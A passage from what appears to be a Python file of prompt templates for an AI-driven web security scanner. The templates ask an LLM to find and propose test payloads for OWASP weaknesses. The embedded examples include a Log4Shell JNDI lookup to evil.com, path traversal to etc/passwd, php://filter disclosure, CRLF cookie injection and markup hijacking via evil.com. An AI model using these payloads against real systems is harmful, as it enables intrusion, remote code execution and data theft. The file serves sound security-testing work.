Backend technology hints (C, C++, Go, or logging library)

EXPLOITATION APPROACH:
Reading stack or memory  
Writing with %n if format string is writable

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete format string payloads (e.g., %x.%x.%x, %n, %s) with the exact parameter to test."""
    
    HTTP_RESPONSE_SPLITTING = """Analyze the following HTTP request for CRLF injection and HTTP response splitting. Identify parameters (e.g., redirect URL, Set-Cookie value, header value) that might be inserted into response headers without proper encoding. Reference WSTG-INPV-15.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Carriage return and line feed injection (\\r\\n or %0d%0a) in headers  
Set-Cookie injection via parameter in redirect or response  
HTTP response queue poisoning (injecting fake response)  
Redirect or Location header injection  
Header injection via user-controlled redirect URL or Referer

ANALYSIS OUTPUT:

INJECTION POINTS:
Parameters that are reflected in Location, Set-Cookie, or other headers  
Redirect URLs or cookie values that might be concatenated into response

SPLITTING VECTORS:
First line of injected response (HTTP/1.1 200 OK)  
Fake Set-Cookie or body to poison cache or client

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete CRLF payloads (e.g., %0d%0aSet-Cookie:evil=1, %0d%0a%0d%0a<body>) with the exact parameter to test."""
    
    MASS_ASSIGNMENT_DETECTION = """Analyze the following HTTP request for mass assignment or auto-binding vulnerabilities. Identify request body or JSON fields that might bind to server-side object properties (e.g., role, isAdmin, password) and allow privilege or data manipulation. Reference WSTG-INPV-20.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Hidden or additional object properties (role, admin, isAdmin, verified)  
Framework-specific binding (Rails strong_params bypass, Django, Spring Boot)  
JSON or form fields that mirror server-side model names  
Registration or profile update endpoints that might bind all fields  
ID or foreign key manipulation via mass assignment

ANALYSIS OUTPUT:

BINDING CANDIDATES:
Body or JSON structure and field names  
Likely server-side model (user, account, profile) and dangerous properties

FRAMEWORK HINTS:
Technology stack from headers or response suggesting Rails, Django, .NET, Spring  
Known mass assignment patterns for that stack

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete mass assignment payloads (e.g., add role=admin, isAdmin=true) with the exact field names and endpoint."""
    
    SECOND_ORDER_INJECTION = """Analyze the following HTTP request and response for second-order or incubated injection. Identify input that is stored and later used in a dangerous context (e.g., stored XSS, second-order SQLi, delayed command execution). Reference WSTG-INPV-14.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
User profile or stored content that is rendered in another page or context  
Registration or upload data used later in query or template  
Stored XSS via profile field, comment, or display name  
Second-order SQLi (data from one request used in query in another)  
File upload content executed or included later  
Delayed or asynchronous processing of stored input

ANALYSIS OUTPUT:

STORAGE POINTS:
Parameters or body that are likely persisted (profile, comment, filename)  
Where that data might be used (admin view, report, email, query)

SECOND-ORDER VECTORS:
Payload that is safe at input but dangerous when retrieved and used  
Chained flow (step 1 store, step 2 trigger)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete second-order payloads (e.g., stored script in profile, SQL in display name used in report) with the exact parameter and trigger flow."""
    
    CODE_INJECTION_ANALYSIS = """Analyze the following HTTP request for server-side code injection and file inclusion (LFI/RFI). Identify parameters that might be used in include, require, eval, or dynamic code execution and assess PHP wrappers, path traversal, and remote include. Reference WSTG-INPV-11.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Local file include (path traversal, .., absolute path)  
Remote file include (http:// or php://input)  
PHP wrappers (php://filter, php://input, data://, expect://)  
eval or similar sink with user input  
Dynamic code execution (deserialize, pickle, unserialize)  
Template or script path parameters (page=, file=, doc=)

ANALYSIS OUTPUT:

INJECTION POINTS:
Parameters that look like file path, template name, or module name  
Technology (PHP, Python, Java, .NET) from headers or response  
Wrapper or protocol that might allow read or execute

EXPLOITATION APPROACH:
LFI to read config or source  
RFI or data:// to execute code  
Filter chain for source disclosure

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete LFI/RFI/code injection payloads (e.g., php://filter/convert.base64-encode/resource=index.php, ..\\\\..\\\\etc\\\\passwd) with the exact parameter to test."""
    
    # ============================================================================
    # INSECURE DESIGN AND BUSINESS LOGIC (OWASP A06:2025, WSTG-BUSL)
    # ============================================================================
    
    BUSINESS_LOGIC_ANALYSIS = """Analyze the following HTTP request and response for business logic vulnerabilities. Identify workflow bypass, quantity or price manipulation, coupon stacking, rate limit circumvention, and time-based logic flaws. Reference WSTG-BUSL-01 through BUSL-07 and OWASP A06.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Workflow or state machine bypass (skip step, reorder, replay)  
Negative quantity or price (negative total, refund abuse)  
Coupon or discount stacking or reuse  
Rate limit or throttling bypass (batch, header manipulation)  
Function use limit bypass (one-time action performed multiple times)  
Time-based logic (expiry, delay, or timing checks)  
Integrity checks on client-supplied totals or hashes

ANALYSIS OUTPUT:

WORKFLOW IDENTIFICATION:
Multi-step process suggested by URL or parameters  
Parameters that represent state or step  
Server-side validation indicators

LOGIC FLAWS:
Where client can override server-side decision  
Parameter that could be manipulated for financial or privilege gain

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete business logic payloads (e.g., quantity=-1, step=final, coupon applied twice) with the exact parameter to test."""
    
    PAYMENT_LOGIC_ANALYSIS = """Analyze the following HTTP request and response for payment and e-commerce logic vulnerabilities. Identify price manipulation, currency confusion, partial payment bypass, race conditions in checkout, and coupon or cart tampering. Reference WSTG-BUSL-10.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Price or amount override (total, subtotal, amount in request)  
Currency parameter manipulation (e.g., weak currency)  
Partial payment or deposit bypass (pay 0 or minimal)  
Race condition in checkout (confirm before deduction)  
Coupon reuse or stacking  
Cart tampering (price per item, quantity)  
Refund or chargeback abuse vectors

ANALYSIS OUTPUT:

PAYMENT FLOW:
Endpoints that handle order, payment, or confirmation  
Parameters that carry amount, currency, or payment method  
Idempotency or duplicate transaction handling

MANIPULATION VECTORS:
Client-side vs server-side price validation  
Where to inject modified amount or currency  
Concurrent request race for double spend or free order

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete payment logic payloads (e.g., amount=0.01, currency=XXX, duplicate confirm) with the exact parameter to test."""
    
    FILE_UPLOAD_ANALYSIS = """Analyze the following HTTP request and response for file upload vulnerabilities. Identify MIME type bypass, double extension, null byte, polyglot files, SVG XSS, and web shell upload potential. Reference WSTG-BUSL-08 and BUSL-09.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
MIME type mismatch (Content-Type vs actual content or extension)  
Double or alternate extension (.php.jpg, .phtml, .phar)  
Null byte or path truncation in filename  
Polyglot files (valid image with embedded script)  
SVG with script or event handler (XSS)  
EXIF or image metadata exploitation  
Upload path traversal (filename with ..)  
Web shell or executable content in allowed type  
Unrestricted file type or missing validation

ANALYSIS OUTPUT:

UPLOAD MECHANISM:
Endpoint and method (multipart, base64, raw)  
Allowed extensions or MIME types stated or inferred  
Storage path or URL pattern for uploaded files

BYPASS VECTORS:
Extension or MIME bypass for script execution  
Image-based XSS or polyglot  
Path or filename manipulation for LFI or overwrite

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete file upload payloads (e.g., shell.php.jpg, SVG with onclick, polyglot GIF) with the exact field names and request format."""
    
    RACE_CONDITION_ANALYSIS = """Analyze the following HTTP request and response for race condition and TOCTOU vulnerabilities. Identify concurrent request exploitation, limit bypass via parallel requests, and double-spend or state corruption. Reference WSTG-BUSL-04.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Concurrent request exploitation (same action sent many times in parallel)  
Limit bypass (one-time coupon, invite, or credit used multiple times)  
Database or file state race (read-modify-write)  
Double-spend or confirm-before-deduct race  
File operation race (upload, delete, replace)  
Token or credit consumption race

ANALYSIS OUTPUT:

RACE-PRONE OPERATIONS:
Endpoints that change state (balance, limit, inventory)  
Lack of locking or atomic operation indicators  
Idempotency key or duplicate detection

EXPLOITATION APPROACH:
Sequence of concurrent requests to trigger race  
Expected outcome (e.g., two coupons applied, double withdrawal)
Tool suggestion (Burp Turbo Intruder, script for parallel requests)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete race condition scenarios (e.g., send 10 parallel redeem requests, parallel checkout) with the exact endpoint and parameters."""
    
    # ============================================================================
    # AUTHENTICATION FAILURES (OWASP A07:2025, WSTG-ATHN)
    # ============================================================================
    
    AUTHENTICATION_BYPASS = """Analyze the following HTTP request and response for authentication bypass opportunities. Identify forced browsing to protected resources, direct API access without auth, and weak or missing authentication checks. Reference WSTG-ATHN-04.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Forced browsing to admin or internal paths without login  
Direct API or endpoint access when auth header or cookie is removed  
Alternative authentication channel (e.g., mobile API with weaker auth)  
Remember-me or persistent token weakness  
Parameter that might disable or bypass auth (debug=1, auth=skip)  
Default or backdoor credentials

ANALYSIS OUTPUT:

AUTH MECHANISM:
How authentication is indicated (cookie, header, parameter)  
Protected vs public path patterns  
Alternative endpoints (API vs web) with different auth

BYPASS VECTORS:
Paths or parameters to test without valid session  
Header or cookie manipulation to bypass check  
Subdomain or host-based auth bypass

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete authentication bypass tests (e.g., remove Cookie, add X-Original-URL, request /admin without login) with the exact request change."""
    
    MFA_BYPASS_ANALYSIS = """Analyze the following HTTP request and response for multi-factor authentication (MFA) bypass possibilities. Identify response manipulation, status code abuse, direct endpoint access after first factor, and MFA fatigue or backup code issues. Reference WSTG-ATHN-11.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Response manipulation (skip MFA step by modifying response or parameter)  
Status code or success flag manipulation  
Direct access to post-MFA endpoint with only password (no second factor)  
MFA fatigue or push bombing (repeated prompts until user accepts)  
Backup or recovery code brute-force (short code, no lockout)  
SIM swap or recovery flow abuse  
Reuse of used OTP or session after MFA

ANALYSIS OUTPUT:

MFA FLOW:
Steps observed (password then OTP, then redirect)  
Parameters that indicate MFA state or completion  
Endpoints for verify-otp, backup-code, or skip

BYPASS VECTORS:
Parameter to set MFA verified without valid code  
Concurrent or replayed request to bypass  
Recovery flow that weakens MFA

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete MFA bypass tests (e.g., step=done, verified=true, replay session) with the exact parameter or flow."""
    
    USER_ENUMERATION = """Analyze the following HTTP request and response for user or account enumeration vectors. Identify differential response (timing, content, status code) between valid and invalid users, and registration or password reset oracles. Reference WSTG-IDNT-04.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Login error message difference (user not found vs wrong password)  
Timing difference (valid user takes longer to respond)  
Password reset or forgot-password (email exists vs not exists)  
Registration (username or email already taken)  
Status code difference (200 vs 404 for valid vs invalid)  
Response body or header that reveals user existence

ANALYSIS OUTPUT:

ENUMERATION POINTS:
Login, registration, forgot-password, or similar endpoints  
Parameters that accept username, email, or account identifier  
Observed or likely response differences

EXPLOITATION APPROACH:
How to automate enumeration (Intruder, script)  
What to compare (response length, time, specific string)
Rate limiting or lockout considerations

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete enumeration tests (e.g., compare login response for valid vs invalid user, password reset for unknown email) with the exact parameter and comparison method."""
    
    CREDENTIAL_ANALYSIS = """Analyze the following HTTP request and response for credential and password handling weaknesses. Identify default credentials, weak password policy, credentials in URL, basic auth over HTTP, and password reset token issues. Reference WSTG-ATHN-01, ATHN-02, ATHN-03.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Default or well-known credentials (admin/admin, guest/guest)  
Password policy (length, complexity, lockout)  
Credentials in URL query or Referer  
Basic authentication over non-HTTPS  
Password reset or token in URL (entropy, expiry, single use)  
Brute-force feasibility (no lockout, short token, weak CAPTCHA)  
Credential stuffing or reuse risk

ANALYSIS OUTPUT:

CREDENTIAL HANDLING:
How credentials are submitted (form, Basic header, bearer)  
Password reset or token flow and token format  
Lockout or rate limiting observed

WEAKNESS ASSESSMENT:
Default account or weak policy indicators  
Token predictability or long validity  
Recommendations for testing (wordlist, reset token brute-force)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete credential tests (e.g., default login, reset token reuse, Basic auth over HTTP) with the exact endpoint and parameters."""
    
    # ============================================================================
    # SOFTWARE AND DATA INTEGRITY (OWASP A08:2025)
    # ============================================================================
    
    DESERIALIZATION_DEEP = """Analyze the following HTTP request and response for insecure deserialization. Identify serialized data in cookies, body, or headers and assess gadget chains, Content-Type manipulation, ViewState, PHP object injection, and YAML deserialization. Reference OWASP A08.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Java serialized object (application/x-java-serialized-object, rO0 base64)  
.NET ViewState or __VIEWSTATE (MAC validation, machineKey)  
PHP unserialize (O:8:object, __wakeup, __destruct)  
Python pickle or YAML load (!!python/object)  
Ruby YAML (Psych, deserialization)  
Serialized data in cookie, hidden field, or API body  
Gadget chain or known dangerous class (Commons Collections, Spring)

ANALYSIS OUTPUT:

SERIALIZED DATA:
Where serialized or encoded object appears (parameter name, format)  
Technology stack suggesting Java, .NET, PHP, Python, Ruby  
Length and encoding (base64, hex) of payload

EXPLOITATION APPROACH:
Known gadget chains for inferred technology  
Content-Type or parameter manipulation to trigger deserialization  
Tool suggestion (ysoserial, phpggc, etc.)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete deserialization payloads (e.g., Java gadget, ViewState without MAC, PHP object) with the exact parameter and encoding."""
    
    PROTOTYPE_POLLUTION = """Analyze the following HTTP request and response for JavaScript prototype pollution. Identify JSON or query parameters that are merged into objects (e.g., __proto__, constructor.prototype) and could lead to XSS, RCE, or privilege escalation. Reference OWASP A08.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
__proto__ or constructor.prototype in JSON body or query  
Deep merge or extend functions that copy prototype properties  
Object assignment without sanitization (lodash, jQuery extend)  
Sinks that use polluted properties (template, eval, redirect)  
Client-side vs server-side (Node.js) prototype pollution  
Pollution to RCE (child_process, exec) or auth bypass (isAdmin)

ANALYSIS OUTPUT:

POLLUTION VECTORS:
Parameters that look like nested JSON (e.g., __proto__.admin=true)  
Technology (Node, frontend framework) from headers or response  
Merge or clone logic that might assign to prototype

SINK IDENTIFICATION:
Where polluted property could be used (template engine, check for isAdmin)  
Impact (DoS, XSS, RCE, privilege escalation)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete prototype pollution payloads (e.g., {"__proto__":{"admin":true}}, constructor.prototype.polluted) with the exact parameter and content type."""
    
    # ============================================================================
    # LOGGING AND ALERTING FAILURES (OWASP A09:2025)
    # ============================================================================
    
    LOGGING_ANALYSIS = """Analyze the following HTTP request and response for security logging and alerting issues. Identify log injection (newline in user input), missing audit trail, log forging, sensitive data in logs, and log4j-style patterns. Reference OWASP A09.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Log injection via newline or control character in user input (\\n, \\r)  
Missing or insufficient audit trail for auth or sensitive actions  
Log forging (fake log lines by injecting newline in logged parameter)  
Sensitive data (passwords, tokens, PII) logged in plain text  
Log4j or Log4Shell patterns (JNDI, ${jndi:}, ldap in headers or parameters)  
Error or debug messages that might be logged with user input

ANALYSIS OUTPUT:

LOGGED INPUT:
Parameters or headers that might be logged (username, URL, User-Agent)  
Technology suggesting Java, log4j, or similar (server header, error format)

INJECTION AND EXPOSURE:
Payload to inject fake log entry or newline  
Sensitive fields that appear in request and might be logged  
JNDI or similar pattern for RCE via logging

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete logging payloads (e.g., %0aFAKE LOG LINE, ${jndi:ldap://evil.com/a}, username with \\n) with the exact parameter to test."""
    
    # ============================================================================
    # MISHANDLING OF EXCEPTIONAL CONDITIONS (OWASP A10:2025, WSTG-ERRH)
    # ============================================================================
    
    ERROR_HANDLING_ANALYSIS = """Analyze the following HTTP request and response for error handling and exceptional condition mishandling. Identify stack trace disclosure, verbose errors, debug mode, enumeration via errors, and fail-open behavior. Reference WSTG-ERRH-01, ERRH-02 and OWASP A10.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Stack trace or full exception in response body  
Verbose error message (file path, line number, SQL fragment)  
Debug or development mode indicators (DEBUG=true, trace)  
Different error response for valid vs invalid input (user enumeration)  
Fail-open vs fail-closed (error defaults to allow or deny)  
Exception handling bypass (trigger exception to skip check)  
Information leakage via error code or message variation

ANALYSIS OUTPUT:

ERROR BEHAVIOR:
What error content is returned (status, body, headers)  
Technology and framework from error format (Django, Spring, .NET)  
Sensitive details disclosed (path, version, query)

ENUMERATION AND FAIL-OPEN:
How to use error differences for enumeration  
Scenario where exception or error leads to security bypass

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete error-triggering payloads (e.g., invalid input for stack trace, parameter to trigger fail-open) with the exact parameter to test."""
    
    # ============================================================================
    # SESSION MANAGEMENT (WSTG-SESS)
    # ============================================================================
    
    SESSION_FIXATION_ANALYSIS = """Analyze the following HTTP request and response for session fixation vulnerabilities. Identify whether session ID is regenerated after login, session ID in URL, and cookie domain or path scope issues. Reference WSTG-SESS-03.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Session ID unchanged after login (fixation: attacker sets ID, victim logs in with it)  
Session ID in URL (query or path) allowing leakage via Referer or logs  
Cookie domain or path too broad (shared across subdomains)  
Pre-authentication session binding (session created before login and reused after)  
Session ID predictability or low entropy

ANALYSIS OUTPUT:

SESSION MECHANISM:
Where session ID is set (Set-Cookie, URL)  
Whether new session is issued at login or password change  
Cookie attributes (Domain, Path, Secure, HttpOnly, SameSite)

FIXATION VECTORS:
How attacker could supply session ID to victim  
Whether post-login session regeneration is present

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete session fixation tests (e.g., send fixed session cookie before login, check if ID changes after login) with the exact steps."""
    
    SESSION_PUZZLING = """Analyze the following HTTP request and response for session variable overloading and session puzzling. Identify shared session variables across different flows that could cause authentication bypass or state confusion. Reference WSTG-SESS-08.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Session variable used for multiple purposes (e.g., same key for role and cart)  
Overwriting critical session data by visiting another flow  
Authentication or authorization state stored in shared session  
Variable collision between user-controlled input and session key  
Privilege or role stored in session and writable via parameter

ANALYSIS OUTPUT:

SESSION USAGE:
Parameters or flows that read or write session  
Inferred session keys (user_id, role, step, token)  
Cross-flow variable reuse

PUZZLING VECTORS:
Flow A sets session key X, flow B uses X for different purpose  
Parameter that might overwrite session (e.g., role=admin in URL)  
Bypass by forcing session state from another flow

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete session puzzling tests (e.g., complete flow A then B, inject session variable via parameter) with the exact request order and parameters."""
    
    # ============================================================================
    # CLIENT-SIDE TESTING (WSTG-CLNT)
    # ============================================================================
    
    CLICKJACKING_ANALYSIS = """Analyze the following HTTP response for clickjacking and UI redressing susceptibility. Identify X-Frame-Options and CSP frame-ancestors, and drag-and-drop or multi-step clickjacking. Reference WSTG-CLNT-09.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Missing or weak X-Frame-Options (DENY, SAMEORIGIN, or allow-from)  
Content-Security-Policy frame-ancestors directive  
UI redressing (invisible frame over button)  
Drag-and-drop clickjacking  
Multi-step or cursor-based clickjacking  
Cross-origin embedding of sensitive actions

ANALYSIS OUTPUT:

FRAME PROTECTION:
X-Frame-Options value if present  
CSP frame-ancestors if present  
Whether page can be embedded in iframe from other origin

ATTACK SCENARIOS:
Sensitive action (transfer, delete, follow) that could be framed  
Needed payload (opacity, positioning, click order)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete clickjacking tests (e.g., embed target in iframe, drag-drop overlay) with the exact HTML or steps."""
    
    OPEN_REDIRECT_ANALYSIS = """Analyze the following HTTP request and response for open redirect vulnerabilities. Identify redirect parameters (url, next, return, redirect) that accept arbitrary URLs or host header-based redirects. Reference WSTG-CLNT-04.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Redirect or next or return URL parameter with insufficient validation  
Host header used for redirect (Host: evil.com)  
javascript: or data: URI in redirect  
Double encoding or bypass (e.g., //evil.com, \\evil.com)  
Redirect chain for OAuth token theft (redirect to attacker then to app)  
Relative path or protocol-relative URL bypass

ANALYSIS OUTPUT:

REDIRECT PARAMETERS:
Parameter names that might control redirect (url, next, return, redirect, dest)  
Validation (allowlist, domain check, prefix) if inferable  
Response: Location header or meta refresh or JavaScript

BYPASS VECTORS:
Payload to redirect to attacker domain  
OAuth or login flow abuse via open redirect

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete open redirect payloads (e.g., url=https://evil.com, next=//evil.com) with the exact parameter name."""
    
    HTML_INJECTION_ANALYSIS = """Analyze the following HTTP request and response for HTML injection (distinct from XSS). Identify stored or reflected HTML injection, dangling markup, meta tag injection, base tag hijacking, and form action hijacking. Reference WSTG-CLNT-03.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
Reflected or stored input rendered as HTML without script execution (filtered script but allowed tags)  
Dangling markup injection (unclosed quote to exfiltrate following content)  
Meta tag injection (refresh, redirect)  
Base tag injection (hijack relative URLs)  
Form action or target hijacking  
HTML injection in email or PDF generation context

ANALYSIS OUTPUT:

INJECTION POINTS:
Parameters reflected in HTML body or attributes  
Context (inside tag, attribute, comment)  
Filter (script blocked but img, base, form allowed)

IMPACT:
Phishing via form action or base href  
Data exfiltration via dangling markup  
Redirect or refresh via meta

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete HTML injection payloads (e.g., <base href="https://evil.com/">, <form action="https://evil.com">, dangling quote) with the exact parameter."""
    
    CSS_INJECTION_ANALYSIS = """Analyze the following HTTP request and response for CSS injection. Identify attribute selector abuse for data exfiltration (e.g., CSRF token), @import exfiltration, and legacy expression() or similar. Reference WSTG-CLNT-05.

CRITICAL OUTPUT REQUIREMENTS:
PLAIN TEXT ONLY - do not use HTML, Markdown, JSON, XML, or any other formatting.
No special formatting characters (no *, -, #, <, >, [ ], {{ }}, etc.).
No code blocks, no tables, and no lists or bullet points.
Use simple line breaks and minimal punctuation (like colons) to structure your response.
The output must be easily readable as plain text in any viewer.
These rules are paramount and must be strictly followed.

FOCUS AREAS:
CSS attribute selectors to exfiltrate attribute values (e.g., input[name=csrf][value^=a])  
@import or url() to send exfiltrated data to attacker server  
expression() or -moz-binding in legacy browsers  
Stored or reflected CSS (style block, style attribute)  
Application that includes user-controlled CSS (theme, custom style)

ANALYSIS OUTPUT:

CSS CONTEXT:
Where user input appears in style or stylesheet  
Same-origin or cross-origin CSS inclusion  
Token or secret in attribute that could be read via selector

EXFILTRATION APPROACH:
Character-by-character or token extraction via selector  
Exfil channel (background-image URL, @import)

SPECIFIC PAYLOADS TO TEST:
Provide 3 to 5 concrete CSS injection payloads (e.g., selector for csrf value, @import to attacker) with the exact parameter or placement."""
    
    BROWSER_STORAGE_ANALYSIS = """Analyze the following HTTP request and response for browser storage security. Identify sensitive data in localStorage or sessionStorage, IndexedDB exposure, service worker cache, and token storage best practices. Reference WSTG-CLNT-12.

